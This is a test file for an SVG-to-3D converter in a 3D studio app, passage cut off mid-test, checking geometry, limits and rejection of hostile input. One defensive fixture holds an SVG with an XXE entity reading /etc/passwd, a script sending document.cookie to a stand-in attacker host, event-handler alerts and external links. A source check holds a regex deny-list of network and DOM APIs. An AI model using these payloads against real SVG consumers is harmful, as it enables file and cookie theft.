// 🧊 3D Studio "SVG to 3D (logo or shape)" (app/mesh3d-svg3d.js).
// Part 1 (plain Node): the SVG reader, curve flattening, outline clean-up, triangulation and solid, checked against INDEPENDENT measurements written in this
//   file (shoelace areas, a dense curve sampling, edge counting, signed volume, point-in-polygon), the limits, hostile input, "no network", the op svg3d_add.
// Part 2 (Chromium, the real Pro screen): Add menu → dialog → paste SVG → numbers → "Use this result" adds a part → one Ctrl+Z removes it.
// Run: node test/feature-svg3d.test.cjs   (M3_ROOT=<folder holding app/> tests another copy; M3_ALL=1 lists every failure; REQUIRE_BROWSER=1 makes a missing browser a failure)
const assert = require("assert"), fs = require("fs"), path = require("path"), http = require("http");
const root = process.env.M3_ROOT ? path.resolve(process.env.M3_ROOT) : path.join(__dirname, "..");
const APP = path.join(root, "app");
const C = require(path.join(APP, "mesh3d-core.js")); globalThis.SyokMesh3DCore = C;
const S = require(path.join(APP, "mesh3d-svg3d.js"));
let n = 0; const failed = [], logs = [];
const t = async (name, fn) => { try { await fn(); n++; console.log(" ✓", name); } catch (e) { console.error(" ✗", name); if (!process.env.M3_ALL) throw e; console.error("   ", e && e.message ? e.message : e); failed.push(name); } };
const near = (a, b, tol, msg) => assert.ok(Math.abs(a - b) <= tol, (msg || "") + " " + a + " vs " + b + " (±" + tol + ")");
const pct = (a, b) => (100 * Math.abs(a - b)) / Math.abs(b);
const svg = (body, vb) => `<svg xmlns="http://www.w3.org/2000/svg" viewBox="${vb || "0 0 100 100"}">${body}</svg>`;
const build = (body, o, vb) => S.svgTo3D(svg(body, vb), o);

// ---- independent measuring tools (they do not use the module under test)
const edgeReport = (pos, idx) => { // every undirected edge must be used by exactly two triangles, once in each direction
  const dir = new Map(); let degenerate = 0;
  for (let i = 0; i < idx.length; i += 3) { const a = idx[i], b = idx[i + 1], c = idx[i + 2]; if (a === b || b === c || a === c) degenerate++; for (const [p, q] of [[a, b], [b, c], [c, a]]) dir.set(p + "_" + q, (dir.get(p + "_" + q) || 0) + 1); }
  let bad = 0; for (const [k, c] of dir) { const [p, q] = k.split("_"); if (c !== 1 || dir.get(q + "_" + p) !== 1) bad++; } return { edges: dir.size, bad, degenerate };
};
const volume = (pos, idx) => { let v = 0; for (let i = 0; i < idx.length; i += 3) { const a = idx[i] * 3, b = idx[i + 1] * 3, c = idx[i + 2] * 3; v += (pos[a] * (pos[b + 1] * pos[c + 2] - pos[b + 2] * pos[c + 1]) - pos[a + 1] * (pos[b] * pos[c + 2] - pos[b + 2] * pos[c]) + pos[a + 2] * (pos[b] * pos[c + 1] - pos[b + 1] * pos[c])) / 6; } return v; };
const shoelace = (pts) => { let a = 0; for (let i = 0; i < pts.length; i++) { const j = (i + 1) % pts.length; a += pts[i][0] * pts[j][1] - pts[j][0] * pts[i][1]; } return a / 2; };
const bboxOf = (pos) => { const mn = [Infinity, Infinity, Infinity], mx = [-Infinity, -Infinity, -Infinity]; for (let i = 0; i < pos.length; i += 3) for (let k = 0; k < 3; k++) { mn[k] = Math.min(mn[k], pos[i + k]); mx[k] = Math.max(mx[k], pos[i + k]); } return { mn, mx, size: mx.map((v, k) => v - mn[k]) }; };
const sampleCubic = (p0, p1, p2, p3, N) => { const o = []; for (let i = 0; i < N; i++) { const t = i / N, u = 1 - t; o.push([u * u * u * p0[0] + 3 * u * u * t * p1[0] + 3 * u * t * t * p2[0] + t * t * t * p3[0], u * u * u * p0[1] + 3 * u * u * t * p1[1] + 3 * u * t * t * p2[1] + t * t * t * p3[1]]); } return o; };
const rnd = ((s) => () => { s = (s * 1664525 + 1013904223) % 4294967296; return s / 4294967296; })(12345);

(async () => {
  // ------------------------------------------------------------------ source facts
  await t("the file says it was written for this studio under the MIT licence, has no third-party library, and contains no home folders or e-mail addresses", async () => {
    const src = fs.readFileSync(path.join(APP, "mesh3d-svg3d.js"), "utf8");
    assert.ok(/Written for this studio, MIT licence/.test(src.slice(0, 600)), "header");
    assert.ok(!/\/home\/|\/Users\/|[\w.+-]+@[\w-]+\.[a-z]{2,}/i.test(src + fs.readFileSync(__filename, "utf8")), "no home folders and no e-mail addresses in the code or this test"); assert.ok(!/vendor\//.test(src), "no vendored library");
    assert.ok(!/(^|[^.\w])(fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon|importScripts|DOMParser|innerHTML|insertAdjacentHTML|eval|document\.write)\s*[(\s]/.test(src.replace(/\/\*[\s\S]*?\*\//g, "").replace(/\/\/.*$/gm, "")), "no network, no DOM parsing, no HTML insertion in the code");
  });

  // ------------------------------------------------------------------ the simplest solids, measured independently
  await t("a rectangle: 60 × 30 mm from a 100 × 50 picture, 3 mm deep: volume = area × depth, 12 triangles, closed", async () => {
    const r = build('<rect x="10" y="20" width="100" height="50"/>', {}, "0 0 200 200"), b = bboxOf(r.pos);
    near(b.size[0], 60, 1e-3); near(b.size[1], 30, 1e-3); near(b.size[2], 3, 1e-6); assert.strictEqual(r.idx.length / 3, 12);
    near(volume(r.pos, r.idx), 60 * 30 * 3, 0.01); near(r.stats.areaMm2, 1800, 0.01); assert.strictEqual(r.stats.watertight, true);
  });
  await t("every edge of every result is shared by exactly two triangles (counted here, independently), with no zero-size triangles", async () => {
    for (const body of ['<rect width="80" height="40"/>', '<circle cx="50" cy="50" r="40"/>', '<polygon points="50,0 61,35 98,35 68,57 79,91 50,70 21,91 32,57 2,35 39,35"/>', '<path fill-rule="evenodd" d="M0 0H100V100H0Z M30 30V70H70V30Z"/>']) {
      const r = build(body); const e = edgeReport(r.pos, r.idx); assert.strictEqual(e.bad, 0, body + " bad edges " + e.bad); assert.strictEqual(e.degenerate, 0); assert.strictEqual(r.stats.watertight, true);
    }
  });
  await t("a circle: the flattened outline's area is within 0.2% of π r² (r = 30 mm), and every chord stays within the tolerance of the true circle", async () => {
    const r = build('<circle cx="50" cy="50" r="50"/>'), R = 30; assert.ok(pct(r.stats.areaMm2, Math.PI * R * R) < 0.2, "area error " + pct(r.stats.areaMm2, Math.PI * R * R).toFixed(4) + "%");
    const ring = r.outline[0]; let worst = 0; for (let i = 0; i < ring.length; i += 2) { const j = (i + 2) % ring.length, mx = (ring[i] + ring[j]) / 2, my = (ring[i + 1] + ring[j + 1] - 0) / 2; worst = Math.max(worst, R - Math.hypot(mx, my - R)); }
    logs.push("circle: area error " + pct(r.stats.areaMm2, Math.PI * R * R).toFixed(4) + "%, largest chord sag " + worst.toFixed(4) + " mm, " + r.stats.triangles + " triangles"); assert.ok(worst <= 0.05 + 0.01, "chord sag " + worst);
    const fine = build('<circle cx="50" cy="50" r="50"/>', { tolMm: 0.005 }); assert.ok(pct(fine.stats.areaMm2, Math.PI * R * R) < 0.03, "a finer tolerance is closer: " + pct(fine.stats.areaMm2, Math.PI * R * R)); assert.ok(fine.stats.triangles > r.stats.triangles);
  });
  await t("a ring made with fill-rule evenodd keeps its hole: volume = π(R² − r²) × depth (within 0.3%), 1 hole, nothing solid in the middle", async () => {
    const r = build('<path fill-rule="evenodd" d="M50 0A50 50 0 1 1 49.99 0ZM50 20A30 30 0 1 0 50.01 20Z"/>'), R = 30, ri = 18; assert.strictEqual(r.stats.holes, 1); assert.strictEqual(r.stats.shapes, 1);
    const want = Math.PI * (R * R - ri * ri) * 3; assert.ok(pct(volume(r.pos, r.idx), want) < 0.3, "volume " + volume(r.pos, r.idx) + " vs " + want); near(volume(r.pos, r.idx), r.stats.areaMm2 * 3, 0.05, "volume = area × depth");
    for (let i = 0; i < r.pos.length; i += 3) assert.ok(Math.hypot(r.pos[i], r.pos[i + 1] - R) > ri - 0.2, "a point inside the hole"); assert.ok(r.outline.length === 2 && Math.sign(shoelace(Array.from({ length: r.outline[0].length / 2 }, (_, i) => [r.outline[0][i * 2], r.outline[0][i * 2 + 1]]))) !== Math.sign(shoelace(Array.from({ length: r.outline[1].length / 2 }, (_, i) => [r.outline[1][i * 2], r.outline[1][i * 2 + 1]]))), "outer and hole run opposite ways");
  });
  await t("the same two circles drawn the same way round with the default fill-rule (nonzero) fill the hole in; drawn opposite ways they keep it", async () => {
    const same = build('<path d="M0 0H100V100H0Z M30 30H70V70H30Z"/>'), opp = build('<path d="M0 0H100V100H0Z M30 30V70H70V30Z"/>'), eo = build('<path fill-rule="evenodd" d="M0 0H100V100H0Z M30 30H70V70H30Z"/>');
    assert.strictEqual(same.stats.holes, 0); near(same.stats.areaMm2, 3600, 0.01); assert.strictEqual(opp.stats.holes, 1); near(opp.stats.areaMm2, 3600 - 576, 0.01); assert.strictEqual(eo.stats.holes, 1); near(eo.stats.areaMm2, 3600 - 576, 0.01);
    const viaStyle = build('<path style="fill-rule:evenodd;fill:#123" d="M0 0H100V100H0Z M30 30H70V70H30Z"/>'); assert.strictEqual(viaStyle.stats.holes, 1, "fill-rule inside style=\"\"");
    const viaGroup = build('<g fill-rule="evenodd"><path d="M0 0H100V100H0Z M30 30H70V70H30Z"/></g>'); assert.strictEqual(viaGroup.stats.holes, 1, "fill-rule inherited from a group");
  });
  await t("the winding is outward: positive signed volume, outer walls point away from the middle, hole walls point into the hole, the top faces +z and the bottom −z", async () => {
    const r = build('<path fill-rule="evenodd" d="M0 0H100V100H0Z M30 30V70H70V30Z"/>'); assert.ok(volume(r.pos, r.idx) > 0); let walls = 0, outOk = 0, inOk = 0, top = 0, bottom = 0;
    for (let i = 0; i < r.idx.length; i += 3) {
      const a = r.idx[i] * 3, b = r.idx[i + 1] * 3, c = r.idx[i + 2] * 3, u = [r.pos[b] - r.pos[a], r.pos[b + 1] - r.pos[a + 1], r.pos[b + 2] - r.pos[a + 2]], v = [r.pos[c] - r.pos[a], r.pos[c + 1] - r.pos[a + 1], r.pos[c + 2] - r.pos[a + 2]];
      const nx = u[1] * v[2] - u[2] * v[1], ny = u[2] * v[0] - u[0] * v[2], nz = u[0] * v[1] - u[1] * v[0]; if (Math.abs(nz) > 1e-9) { if (nz > 0 && r.pos[a + 2] > 2.9) top++; if (nz < 0 && r.pos[a + 2] < 0.1) bottom++; assert.ok(!(nz > 0 && r.pos[a + 2] < 0.1) && !(nz < 0 && r.pos[a + 2] > 2.9), "a cap faces the wrong way"); continue; }
      walls++; const cx = (r.pos[a] + r.pos[b] + r.pos[c]) / 3, cy = (r.pos[a + 1] + r.pos[b + 1] + r.pos[c + 1]) / 3 - 30, outer = Math.max(Math.abs(cx), Math.abs(cy)) > 28; // the plate is 60 wide, the hole 24 wide
      if (outer) { if (nx * cx + ny * cy > 0) outOk++; } else if (nx * cx + ny * cy < 0) inOk++;
    }
    assert.ok(walls > 0 && top > 0 && bottom > 0); assert.strictEqual(outOk + inOk, walls, "every wall faces away from the solid (" + (outOk + inOk) + " of " + walls + ")");
  });
  await t("a star: the outline's area matches the polygon given (shoelace, scaled to the width), 10 corners kept, closed", async () => {
    const P = [[50, 0], [61, 35], [98, 35], [68, 57], [79, 91], [50, 70], [21, 91], [32, 57], [2, 35], [39, 35]], r = build('<polygon points="' + P.map((p) => p.join(",")).join(" ") + '"/>'), s = 60 / 96;
    near(r.stats.areaMm2, Math.abs(shoelace(P)) * s * s, 0.01); assert.strictEqual(r.outline[0].length / 2, 10); assert.strictEqual(r.stats.watertight, true); near(r.stats.widthMm, 60, 1e-3);
    const poly = build('<polyline points="0,0 100,0 100,50 0,50"/>'); near(poly.stats.areaMm2, 1800, 0.01); // a polyline is closed as a fill
  });
  await t("a path with arcs and curves: a half disc (arc), a cubic bump and a quadratic bump match a dense independent sampling to within 0.1%", async () => {
    const half = build('<path d="M10 50A40 40 0 0 1 90 50Z"/>'); near(half.stats.areaMm2, (Math.PI * 1600 / 2) * 0.75 * 0.75, (Math.PI * 1600 / 2) * 0.5625 * 0.002, "arc area"); near(half.stats.heightMm, 30, 0.03);
    const cub = build('<path d="M0 100C0 0 100 0 100 100Z"/>'); const dense = sampleCubic([0, 100], [0, 0], [100, 0], [100, 100], 40000), ref = Math.abs(shoelace(dense)) * 0.36; let len = 0; for (let i = 0; i < dense.length; i++) { const j = (i + 1) % dense.length; len += Math.hypot(dense[j][0] - dense[i][0], dense[j][1] - dense[i][1]); } len *= 0.6;
    // a polygon whose corners lie on the curve and whose chords sag at most `tol` loses at most tol × (curve length) of area: that is the proven bound, and a ten times finer tolerance must come ten times closer
    assert.ok(ref - cub.stats.areaMm2 >= 0 && ref - cub.stats.areaMm2 <= 0.05 * len, "cubic " + cub.stats.areaMm2 + " vs " + ref + " (bound " + (0.05 * len).toFixed(2) + ")"); const cubFine = build('<path d="M0 100C0 0 100 0 100 100Z"/>', { tolMm: 0.005 }); assert.ok(pct(cubFine.stats.areaMm2, ref) < 0.03, "cubic at 0.005 mm: " + pct(cubFine.stats.areaMm2, ref));
    const q = build('<path d="M0 100Q50 -100 100 100Z"/>', { tolMm: 0.005 }); const qref = Math.abs(shoelace(sampleCubic([0, 100], [100 / 3, -33.333333], [200 / 3, -33.333333], [100, 100], 40000))) * 0.36; assert.ok(pct(q.stats.areaMm2, qref) < 0.1, "quadratic " + q.stats.areaMm2 + " vs " + qref);
    const smooth = build('<path d="M0 50C0 0 50 0 50 50S100 100 100 50L100 100H0Z"/>'), tq = build('<path d="M0 0Q25 50 50 0T100 0V50H0Z"/>'); assert.strictEqual(smooth.stats.watertight && tq.stats.watertight, true);
    const flags = build('<path d="M10 50a40 40 0 00 80 0z"/>'); near(flags.stats.widthMm, 60, 1e-3); assert.ok(flags.stats.areaMm2 > 0, "arc flags written without spaces (a40 40 0 00 80 0)");
  });
  await t("relative and absolute commands, H and V, implicit repeats and a second Z start all give the same shape", async () => {
    const A = build('<path d="M10 10L90 10L90 90L10 90Z"/>'), B = build('<path d="m10 10 80 0 0 80 -80 0z"/>'), Cc = build('<path d="M10 10H90V90H10Z"/>'); near(A.stats.areaMm2, B.stats.areaMm2, 1e-6); near(A.stats.areaMm2, Cc.stats.areaMm2, 1e-6);
    const two = build('<path d="M0 0H40V40H0ZM60 60H100V100H60Z"/>'); assert.strictEqual(two.stats.shapes, 2); const s = 60 / 100; near(two.stats.areaMm2, 2 * 1600 * s * s, 0.01);
  });
  await t("transforms: rotate(90) swaps width and height, translate does not change the size, scale and matrix (a mirror) keep the area, groups multiply", async () => {
    const plain = build('<rect width="100" height="50"/>'), rot = build('<rect width="100" height="50" transform="rotate(90)"/>'), tr = build('<rect width="100" height="50" transform="translate(30 40)"/>');
    near(rot.stats.widthMm, 60, 1e-3); near(rot.stats.heightMm, 120, 0.01); near(tr.stats.heightMm, 30, 1e-3); near(rot.stats.areaMm2, plain.stats.areaMm2 * 4, 0.05);
    const grp = build('<g transform="scale(2)"><g transform="translate(10 10) scale(0.5)"><rect width="100" height="50"/></g></g>'); near(grp.stats.heightMm, 30, 1e-3);
    const mat = build('<rect width="100" height="50" transform="matrix(1 0 0 -1 0 0)"/>'); near(mat.stats.heightMm, 30, 1e-3); assert.strictEqual(mat.stats.watertight, true); assert.ok(volume(mat.pos, mat.idx) > 0, "a mirror (matrix) does not turn the solid inside out");
    const rot45 = build('<rect width="100" height="100" transform="rotate(45 50 50)"/>'); near(rot45.stats.heightMm, 60, 0.05); near(rot45.stats.areaMm2, 1800, 1.5); const sk = build('<rect width="100" height="100" transform="skewX(45)"/>'); near(sk.stats.widthMm, 60, 1e-3); near(sk.stats.areaMm2, 60 * 60 / 4, 1);
  });
  await t("viewBox: the picture's own size does not change the result, a different width/height with the same viewBox does not, and preserveAspectRatio=\"none\" stretches", async () => {
    const a = S.svgTo3D('<svg viewBox="0 0 100 100"><rect width="100" height="50"/></svg>'), b = S.svgTo3D('<svg width="400" height="200" viewBox="0 0 100 100"><rect width="100" height="50"/></svg>'), c = S.svgTo3D('<svg width="2in" height="1in" viewBox="0 0 100 100" preserveAspectRatio="none"><rect width="100" height="50"/></svg>');
    near(a.stats.heightMm, 30, 1e-3); near(b.stats.heightMm, 30, 1e-3); near(c.stats.heightMm, 15, 0.01); const d = S.svgTo3D('<svg viewBox="50 50 100 100"><rect x="50" y="50" width="100" height="100"/></svg>'); near(d.stats.widthMm, 60, 1e-3);
    const doc = S.parseSvg('<svg viewBox="0 0 24 12" width="48" height="24"><rect width="24" height="12"/></svg>'); assert.deepStrictEqual(doc.viewBox, [0, 0, 24, 12]);
  });

  // ------------------------------------------------------------------ overlaps, touching, many holes
  await t("overlapping shapes are merged (not double counted): two overlapping squares = their union, one solid, closed; shapes that only share an edge join into one", async () => {
    const r = build('<rect width="60" height="60"/><rect x="30" y="30" width="60" height="60"/>'), s = 60 / 90; near(r.stats.areaMm2, (3600 + 3600 - 900) * s * s, 0.01); assert.strictEqual(r.stats.shapes, 1); assert.strictEqual(r.stats.watertight, true);
    const abut = build('<rect width="50" height="50"/><rect x="50" width="50" height="50"/>'); assert.strictEqual(abut.stats.shapes, 1); near(abut.stats.areaMm2, 60 * 30, 0.01); assert.strictEqual(abut.stats.watertight, true); assert.strictEqual(abut.stats.triangles, 12, "the shared edge disappears: it is one rectangle");
  });
  await t("a bow-tie (two shapes touching at one corner) and a self-crossing polygon stay closed solids", async () => {
    const bow = build('<polygon points="0,0 100,0 0,100 100,100"/>'); assert.strictEqual(bow.stats.shapes, 2); assert.strictEqual(bow.stats.watertight, true); assert.strictEqual(edgeReport(bow.pos, bow.idx).bad, 0);
    const pent = build('<polygon points="50,0 81,95 2,35 98,35 19,95"/>'); assert.strictEqual(pent.stats.watertight, true); assert.strictEqual(pent.stats.holes, 0, "nonzero: the middle of a pentagram is filled"); const eo = build('<polygon fill-rule="evenodd" points="50,0 81,95 2,35 98,35 19,95"/>'); assert.ok(eo.stats.areaMm2 < pent.stats.areaMm2 - 1, "evenodd leaves the middle empty"); assert.strictEqual(eo.stats.holes, 0); assert.strictEqual(eo.stats.shapes, 5, "five separate points that only touch the empty middle");
  });
  await t("letter-like shapes: an O (1 hole), a B (2 holes joined to the outline), an 8 and a shape with an island inside a hole are all closed with the right hole count", async () => {
    const o = build('<path fill-rule="evenodd" d="M50 0A50 50 0 1 1 49.9 0ZM50 25A25 25 0 1 0 50.1 25Z"/>'); assert.strictEqual(o.stats.holes, 1);
    const B = build('<path fill-rule="evenodd" d="M0 0H60Q100 0 100 30Q100 48 80 50Q100 52 100 75Q100 100 60 100H0Z M20 15V40H55Q75 40 75 28Q75 15 55 15Z M20 60V85H55Q80 85 80 72Q80 60 55 60Z"/>'); assert.strictEqual(B.stats.holes, 2); assert.strictEqual(B.stats.watertight, true);
    const eight = build('<path fill-rule="evenodd" d="M50 0A30 30 0 1 1 49.9 0ZM50 10A20 20 0 1 0 50.1 10ZM50 50A40 40 0 1 1 49.9 50ZM50 60A30 30 0 1 0 50.1 60Z" transform="translate(0 0)"/>'); assert.strictEqual(eight.stats.watertight, true);
    const island = build('<path fill-rule="evenodd" d="M0 0H100V100H0Z M10 10H90V90H10Z M30 30H70V70H30Z M40 40H60V60H40Z"/>'); assert.strictEqual(island.stats.shapes, 2, "frame + island"); assert.strictEqual(island.stats.holes, 2); assert.strictEqual(island.stats.watertight, true); near(island.stats.areaMm2, (10000 - 6400 + 1600 - 400) * 0.36, 0.05);
  });
  await t("a plate with 1 to 30 random polygon holes (300 random cases): always closed, hole count right, every triangle edge shared by two", async () => {
    let bad = 0, tot = 0;
    for (let trial = 0; trial < 300; trial++) {
      const k = 1 + Math.floor(rnd() * 30), holes = []; let d = "M0 0H400V300H0Z";
      for (let i = 0; i < k; i++) for (let tries = 0; tries < 50; tries++) { const r = 4 + rnd() * 20, x = r + 5 + rnd() * (390 - 2 * r), y = r + 5 + rnd() * (290 - 2 * r); if (holes.every((h) => Math.hypot(h.x - x, h.y - y) > h.r + r + 3)) { holes.push({ x, y, r }); const sides = 3 + Math.floor(rnd() * 6), pts = []; for (let j = 0; j < sides; j++) { const a = (-j / sides) * 2 * Math.PI; pts.push((x + r * Math.cos(a)).toFixed(2) + " " + (y + r * Math.sin(a)).toFixed(2)); } d += " M" + pts.join(" L") + "Z"; break; } }
      tot++; const r = S.svgTo3D(svg('<path fill-rule="evenodd" d="' + d + '"/>', "0 0 400 300"), { base: trial % 3 === 0 }); const e = edgeReport(r.pos, r.idx); if (!r.stats.watertight || r.stats.holes !== holes.length || e.bad || e.degenerate) { bad++; if (bad < 4) console.error("   bad trial", trial, holes.length, r.stats.holes, e); }
    }
    assert.strictEqual(bad, 0, bad + " of " + tot + " random plates were not closed solids with the right number of holes");
  });
  await t("a wild self-crossing outline (600 random corners) is still a closed solid under both fill rules, and its area equals the sum of its pieces' areas", async () => {
    const pts = []; for (let i = 0; i < 600; i++) { const a = i * 2.399963; pts.push((50 + 50 * Math.cos(a * 7)).toFixed(3) + "," + (50 + 50 * Math.sin(a * 5)).toFixed(3)); }
    for (const rule of ["nonzero", "evenodd"]) { const r = build('<polygon fill-rule="' + rule + '" points="' + pts.join(" ") + '"/>'); assert.strictEqual(r.stats.watertight, true, rule); const e = edgeReport(r.pos, r.idx); assert.strictEqual(e.bad, 0); near(volume(r.pos, r.idx), r.stats.areaMm2 * 3, r.stats.areaMm2 * 3 * 1e-3 + 0.5, rule + " volume = area × depth"); }
  });
  await t("many shapes: 2,000 circles in one picture become 2,000 closed shapes in a few seconds", async () => {
    let c = ""; for (let i = 0; i < 2000; i++) c += `<circle cx="${(i % 50) * 10 + 5}" cy="${Math.floor(i / 50) * 10 + 5}" r="4"/>`; const t0 = Date.now(), r = S.svgTo3D(svg(c, "0 0 500 400")); const dt = Date.now() - t0;
    assert.strictEqual(r.stats.shapes, 2000); assert.strictEqual(r.stats.watertight, true); logs.push("2,000 circles: " + r.stats.triangles + " triangles in " + dt + " ms"); assert.ok(dt < 30000, "too slow " + dt);
  });
  await t("20,000 corners with a wavy edge (many inward corners) finish in well under a minute, closed, and the time is printed", async () => {
    const p = []; for (let i = 0; i < 20000; i++) { const a = (i / 20000) * 2 * Math.PI; p.push((500 + 400 * Math.cos(a) + 30 * Math.sin(a * 17)).toFixed(2) + "," + (500 + 400 * Math.sin(a)).toFixed(2)); }
    const t0 = Date.now(), r = build('<polygon points="' + p.join(" ") + '"/>', {}, "0 0 1000 1000"), dt = Date.now() - t0; logs.push("20,000 corners: " + r.stats.triangles + " triangles in " + dt + " ms"); assert.strictEqual(r.stats.watertight, true); assert.ok(dt < 60000, "too slow " + dt);
  });

  // ------------------------------------------------------------------ settings
  await t("depth, width and mirror: the size follows the settings, and mirroring an asymmetric shape flips it left-right (area unchanged, still outward and closed)", async () => {
    const tri = '<polygon points="0,0 100,0 0,100"/>', a = build(tri, { widthMm: 40, depthMm: 5 }), m = build(tri, { widthMm: 40, depthMm: 5, mirror: true });
    near(bboxOf(a.pos).size[0], 40, 1e-3); near(bboxOf(a.pos).size[2], 5, 1e-6); near(m.stats.areaMm2, a.stats.areaMm2, 1e-6); assert.ok(volume(m.pos, m.idx) > 0 && m.stats.watertight);
    // the right angle sits at the bottom-left in the picture (y down: (0,0) is top-left, so the hypotenuse runs top-right to bottom-left… the long flat side is the top). Mirrored, the vertical side moves from the left to the right.
    const leftHeavy = (r) => { let l = 0, rr = 0; for (let i = 0; i < r.pos.length; i += 3) { if (r.pos[i + 1] < 5) { if (r.pos[i] < 0) l++; else rr++; } } return [l, rr]; };
    const A = leftHeavy(a), M = leftHeavy(m); assert.ok((A[0] > A[1]) !== (M[0] > M[1]), "the low end of the triangle changes sides: " + A + " vs " + M);
  });
  await t("a base plate: closed, the size grows by the margin on every side, volume = plate + shape, and a hole in the shape shows the plate", async () => {
    const r = build('<path fill-rule="evenodd" d="M0 0H100V50H0Z M30 15H70V35H30Z"/>', { base: true, baseThicknessMm: 2, baseMarginMm: 4, depthMm: 3 }), s = r.stats; assert.strictEqual(s.watertight, true); assert.strictEqual(edgeReport(r.pos, r.idx).bad, 0);
    near(s.baseWidthMm, 68, 0.01); near(s.baseHeightMm, 38, 0.01); near(bboxOf(r.pos).size[0], 68, 0.01); near(bboxOf(r.pos).size[2], 5, 1e-5); const footprint = 60 * 30 - 24 * 12; near(volume(r.pos, r.idx), 68 * 38 * 2 + footprint * 3, 0.5);
    assert.strictEqual(s.holes, 1); assert.ok(r.pos.some((v, i) => i % 3 === 2 && Math.abs(v - 2) < 1e-6), "the plate's top is at its thickness");
  });
  await t("settings out of range are refused in plain words: width, depth, tolerance, plate margin", async () => {
    for (const [o, re] of [[{ widthMm: 0 }, /width must be between/], [{ widthMm: 5000 }, /width must be between/], [{ depthMm: 0 }, /depth must be between/], [{ tolMm: 0.0001 }, /tolerance must be between/], [{ tolMm: 50 }, /tolerance must be between/], [{ base: true, baseMarginMm: 0.1 }, /margin must be between/], [{ base: true, baseThicknessMm: 0 }, /thickness must be between/]]) assert.throws(() => build('<rect width="10" height="10"/>', o), re);
  });
  await t("the same picture and settings always give the same bytes (no randomness, no clock)", async () => {
    const body = '<path fill-rule="evenodd" d="M0 0H100V100H0Z M30 30V70H70V30Z"/><circle cx="50" cy="50" r="10"/>', a = build(body, { base: true }), b = build(body, { base: true });
    assert.ok(Buffer.compare(Buffer.from(a.pos.buffer), Buffer.from(b.pos.buffer)) === 0 && Buffer.compare(Buffer.from(a.idx.buffer), Buffer.from(b.idx.buffer)) === 0);
  });

  // ------------------------------------------------------------------ ignored things, hostile input, limits
  await t("what is ignored is listed in plain words: strokes, stroke-only shapes, text, image, gradient, filter, clip path, style sheet, use, hidden shapes — and the fills still get made", async () => {
    const r = S.svgTo3D(svg('<defs><linearGradient id="g"><stop offset="0"/></linearGradient></defs><style>.a{fill:red}</style><rect width="50" height="50" stroke="red" stroke-width="4"/><circle cx="80" cy="80" r="10" fill="url(#g)"/><circle cx="20" cy="80" r="5" fill="none" stroke="black"/><text x="1" y="1">Hi</text><image href="pic.png" width="5" height="5"/><use href="#g"/><rect width="9" height="9" display="none"/><rect width="9" height="9" filter="url(#f)" clip-path="url(#c)" fill="#f00"/><line x1="0" y1="0" x2="9" y2="9" stroke="red"/>')), L = r.stats.ignored.join(" | ");
    for (const re of [/strokes/, /stroke-only/, /text/, /image/, /gradient/, /use \/ link/, /hidden/, /filter/, /clip path/, /style sheet/, /line/]) assert.ok(re.test(L), re + " in: " + L); assert.ok(r.stats.shapes >= 1 && r.stats.watertight); assert.ok(r.stats.ignored.every((x) => / × \d+$/.test(x)), "each entry carries a count");
  });
  await t("hostile SVG: <script>, event handlers, external href / url() / <use>, a DOCTYPE with an external entity, nested junk — never run, never opened, the safe shape is still built and every item is listed", async () => {
    const evil = `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" viewBox="0 0 100 100"><script>document.location='http://evil.example/'+document.cookie</script><script type="text/javascript"><![CDATA[ fetch("http://evil.example") ]]></script><image href="http://evil.example/x.png" onerror="alert(2)"/><use xlink:href="https://evil.example/a.svg#x"/><foreignObject><iframe src="http://evil.example"/></foreignObject><a href="javascript:alert(3)"><rect width="40" height="40" fill="url(http://evil.example/p)" onclick="alert(4)"/></a><rect x="50" y="50" width="40" height="40" fill="&xxe;"/><text>&xxe;</text></svg>`;
    const r = S.svgTo3D(evil), L = r.stats.ignored.join(" | "); assert.ok(r.stats.shapes >= 1 && r.stats.watertight); for (const re of [/script \(never run\)/, /event handlers/, /image \(never loaded\)/, /use \/ link \(never followed\)/, /external reference \(never fetched\)/, /custom entity definitions \(never expanded\)/, /embedded page content/]) assert.ok(re.test(L), re + " in " + L);
    assert.ok(!/passwd|evil\.example/.test(L), "the list does not echo attacker text");
  });
  await t("numbers that are absurd are refused with a clear message: 1e308 coordinates, 1e999, huge transforms, a NaN in a transform", async () => {
    for (const body of ['<path d="M0 0L1e308 1e308L0 1e308Z"/>', '<path d="M0 0L1e999 5L0 9Z"/>', '<rect width="1e12" height="5"/>', '<rect width="10" height="10" transform="scale(1e9)"/>', '<polygon points="0,0 1e30,0 0,1e30"/>']) assert.throws(() => S.svgTo3D(svg(body)), /too large to use/, body);
    const nan = build('<rect width="10" height="10" transform="translate(abc)"/>'); assert.ok(nan.stats.ignored.some((x) => /transform not understood/.test(x)), "a broken transform is ignored and said so");
    const bad = build('<path d="M0 0 L50 0 L50 50 Q Z"/>'); assert.ok(bad.stats.ignored.some((x) => /path data errors/.test(x)), "broken path data keeps what was read and says so");
  });
  await t("limits: more than 2 MB is refused before anything is read; more than 200,000 flattened points is refused; more than 50,000 elements is refused; deep nesting is refused", async () => {
    const big = svg('<rect width="10" height="10"/>') + " ".repeat(2 * 1024 * 1024); assert.throws(() => S.svgTo3D(big), /bigger than 2 MB/);
    const edge = svg('<rect width="10" height="10"/>').padEnd(2 * 1024 * 1024, " "); assert.strictEqual(S.svgTo3D(edge).stats.watertight, true, "exactly 2 MB is allowed");
    let d = "M0 0"; for (let i = 0; i < 700; i++) d += `C${i % 2 ? 1000 : 0} 0 ${i % 2 ? 0 : 1000} 1000 ${i % 7 * 10} ${i}`; d += "Z";
    assert.throws(() => S.svgTo3D(svg('<path d="' + d + '"/>', "0 0 1000 1000"), { widthMm: 1000, tolMm: 0.005 }), /more than 200,000 path points/);
    assert.throws(() => S.svgTo3D(svg("<g/>".repeat(50001) + '<rect width="5" height="5"/>')), /more than 50,000 elements/);
    assert.throws(() => S.svgTo3D(svg("<g>".repeat(80) + '<rect width="5" height="5"/>' + "</g>".repeat(80))), /nested more than 64 levels/);
    assert.strictEqual(S.LIMITS.MAX_BYTES, 2 * 1024 * 1024); assert.strictEqual(S.LIMITS.MAX_POINTS, 200000);
  });
  await t("inputs that are not usable are refused in plain words: empty, not an SVG, no filled shapes (only strokes or text), shapes with no width, too tall", async () => {
